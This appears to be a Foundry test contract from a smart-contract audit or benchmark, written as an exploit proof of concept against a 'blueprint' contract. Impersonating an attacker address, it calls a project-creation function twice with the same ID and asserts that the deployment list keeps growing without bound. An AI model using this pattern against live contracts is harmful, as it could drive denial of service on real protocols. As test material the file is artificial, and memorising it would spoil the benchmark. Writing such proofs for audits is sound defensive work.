// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L03_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Dust strings satisfy non-empty validation with minimal calldata
        bytes32 pid = keccak256("p1");
        vm.prank(ATTACKER);
        blueprint.createProjectIDAndDeploymentRequest(pid, "a", "b");

        // Attempt to grow deploymentIdList for the same project
        vm.prank(ATTACKER);
        (bool okSecond,) = address(blueprint).call(
            abi.encodeWithSignature("createProjectIDAndDeploymentRequest(bytes32,string,string)", pid, "a", "b")
        );
        // Harmful outcome: repeated calls succeed and grow the list unboundedly
        assertTrue(okSecond, "second call reverted - no unbounded growth");
    }
}
